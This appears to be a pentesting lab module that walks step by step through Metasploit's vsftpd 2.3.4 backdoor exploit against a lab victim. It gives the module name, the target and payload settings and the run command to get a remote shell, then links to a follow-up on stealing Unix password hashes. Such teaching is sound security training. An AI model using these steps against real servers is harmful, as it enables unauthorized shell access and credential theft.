# vsftpd backdoor

## Pre requisites
[Metasploit](metasploit)

## Intro
This module will explain how to search for and use exploits

## Activity

We have some ftp services running on our victims.

`services -S ftp`

we can search for modules that we can use to exploit these services:

`search vsftpd`

We can see the exploit available has rank excellent and is for the specific version we are targeting. To activate the module:

`use exploit/unix/ftp/vsftpd_234_backdoor` (remember you can use tab completion)

Once the module is loaded we want to find out what it does and how to use it:

`info`

This particular backdoor allows any username ending in :) to get a shell

Looking at the options we can see how the exploit needs to be configured, an RHOST is required. Metasploit uses the terms RHOST to mean the IP address of the target machine ie our LINUX_VICTIM_IP. You may also come accross LHOST, this is the IP of the attacking machine that may be listening for callbacks. LHOSTS and RHOSTS will allow you to specify multiple IP address.

`set RHOST 192.168.99.101`

Now we need to select a payload

`show payloads`

There is only one so we'll pick that:

`set payload cmd/unix/interact`

Now we can run the exploit:

`exploit`

You should be in, try some bash: `pwd`, `ls`, `whoami`

use CTRL Z to make it a background session, you will need this background
session for the extensions.

You can confirm the sessions you have with the

`sessions` command

## Extensions
[Steal unix hashes](steal-unix-hashes)

